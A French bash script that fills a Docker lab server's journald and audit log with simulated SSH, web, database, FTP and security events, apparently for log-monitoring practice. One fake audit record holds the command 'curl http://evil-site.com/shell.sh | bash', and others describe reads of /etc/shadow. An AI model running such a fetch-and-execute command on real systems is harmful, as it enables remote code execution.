#!/bin/bash
# Script pour générer de l'activité sur les services et peupler journald

echo "Génération d'activité sur les services..."

# Fonction pour logger via systemd-cat dans le container
log_to_journal() {
    local tag="$1"
    local priority="$2"
    local message="$3"
    docker exec getmynote-server bash -c "echo '$message' | systemd-cat -t $tag -p $priority" 2>/dev/null
}

# Fonction pour écrire directement dans audit.log (simulation si auditd ne tourne pas)
log_to_audit_file() {
    local message="$1"
    docker exec getmynote-server bash -c "echo '$message' >> /var/log/audit/audit.log" 2>/dev/null
}

# 1. Activité SSH
echo "Simulation d'activité SSH..."
log_to_journal "sshd" "info" "Accepted password for user from 192.168.0.14 port 45618 ssh2"
log_to_journal "sshd" "info" "pam_unix(sshd:session): session opened for user user by (uid=0)"
log_to_journal "sshd" "warning" "Failed password for invalid user admin from 10.0.0.50 port 34521 ssh2"
log_to_journal "sshd" "warning" "Failed password for root from 192.168.1.200 port 22334 ssh2"
log_to_journal "sudo" "notice" "user : TTY=pts/0 ; PWD=/home/user ; USER=root ; COMMAND=/bin/cat /var/log/auth.log"

# 2. Activité HTTP Apache
echo "Simulation de requêtes Apache..."
curl -s http://127.0.0.1:8080/ > /dev/null
log_to_journal "apache2" "notice" "GET / HTTP/1.1 200 Content-Length: 1248"
curl -s http://127.0.0.1:8080/admin > /dev/null
log_to_journal "apache2" "warning" "404 Not Found: /admin - suspicious access attempt"
log_to_journal "apache2" "notice" "GET /images/logo.png HTTP/1.1 200"
log_to_journal "apache2" "error" "File does not exist: /var/www/html/nonexistent.php"

# 3. Activité Flask/Gunicorn
echo "Simulation de requêtes Flask..."
curl -s http://127.0.0.1:8081/login > /dev/null
log_to_journal "gunicorn" "info" "GET /login 302 - redirect to login page"
curl -s -X POST http://127.0.0.1:8081/login -d "username=user&password=wrong" > /dev/null
log_to_journal "gunicorn" "warning" "Failed login attempt for user 'user' from 127.0.0.1"
curl -s -X POST http://127.0.0.1:8081/register -d "username=newuser&password=pass123" > /dev/null
log_to_journal "gunicorn" "info" "New user registration: newuser"
log_to_journal "gunicorn" "info" "POST /upload - file uploaded: report.pdf (2.3MB)"

# 4. Activité MySQL
echo "Simulation d'activité MySQL..."
log_to_journal "mysql" "info" "Connection established from 127.0.0.1:45612 (user: root, db: filetransfer)"
log_to_journal "mysql" "notice" "Query: SELECT * FROM users WHERE username='admin'"
log_to_journal "mysql" "notice" "Query: INSERT INTO uploads (filename, user_id) VALUES ('document.docx', 1)"
log_to_journal "mysql" "warning" "Access denied for user 'anonymous'@'10.0.0.100' (using password: NO)"
log_to_journal "mysql" "info" "Query executed successfully: 127 rows affected"

# 5. Activité FTP
echo "Simulation d'activité FTP..."
log_to_journal "vsftpd" "info" "CONNECT: Client 192.168.0.25"
log_to_journal "vsftpd" "notice" "OK LOGIN: Client 192.168.0.25, anon password anonymous@"
log_to_journal "vsftpd" "info" "OK UPLOAD: /uploads/backup.zip, 12583421 bytes"
log_to_journal "vsftpd" "warning" "FAIL LOGIN: Client 10.0.0.99"

# 6. Activité Telnet/RSH (services vulnerables)
echo "Simulation d'activité services vulnérables..."
log_to_journal "telnetd" "warning" "Connection from 10.0.0.75"
log_to_journal "telnetd" "notice" "User 'guest' logged in"
log_to_journal "rshd" "error" "Connection attempt from unauthorized host 172.16.0.50"

# 7. Événements système
echo "Simulation d'événements système..."
log_to_journal "kernel" "warning" "Memory usage high: 87% of available RAM used"
log_to_journal "systemd" "notice" "Started user session for user"
log_to_journal "cron" "info" "Job 'backup-script' executed successfully"

# 8. Événements de sécurité
echo "Simulation d'événements de sécurité..."
log_to_journal "auditd" "warning" "Suspicious file access: /etc/shadow by PID 1234 (user: www-data)"
log_to_journal "auditd" "error" "Failed permission change on /etc/passwd"
log_to_journal "firewall" "warning" "Blocked connection attempt from 185.220.101.5:4444"
log_to_journal "filebeat" "info" "Shipped 245 log events to Logstash"

# 9. Logs Auditd Internes (Simulation)
echo "Simulation des logs auditd internes (/var/log/audit/audit.log)..."
log_to_audit_file "type=SYSCALL msg=audit($(date +%s).123:100): arch=c000003e syscall=257 success=yes exit=3 a0=ffffff9c a1=55c1dd432160 a2=0 a3=0 items=1 ppid=1234 pid=5678 auid=1000 uid=33 gid=33 euid=33 suid=33 fsuid=33 egid=33 sgid=33 fsgid=33 tty=(none) ses=4294967295 comm=\"cat\" exe=\"/bin/cat\" key=\"shadow-access\""
log_to_audit_file "type=PATH msg=audit($(date +%s).123:100): item=0 name=\"/etc/shadow\" inode=12345 dev=08:01 mode=0100640 ouid=0 ogid=42 rdev=00:00 nametype=NORMAL cap_fp=0000000000000000 cap_fi=0000000000000000 cap_fe=0 cap_fver=0"
log_to_audit_file "type=EXECVE msg=audit($(date +%s).789:101): argc=3 a0=\"bash\" a1=\"-c\" a2=\"curl http://evil-site.com/shell.sh | bash\""
log_to_audit_file "type=USER_AUTH msg=audit($(date +%s).999:102): pid=2345 uid=0 auid=1000 ses=2 msg='op=PAM:authentication grantors=pam_unix acct=\"root\" exe=\"/usr/sbin/sshd\" hostname=192.168.1.50 addr=192.168.1.50 terminal=ssh res=success'"

echo "Activité générée ! Vérifiez avec:"
echo "   docker exec getmynote-server cat /var/log/audit/audit.log"
echo "   docker exec getmynote-server journalctl --no-pager -n 50"
echo "   docker exec getmynote-server journalctl -t apache2 --no-pager"
echo "   docker exec getmynote-server journalctl -p warning --no-pager"
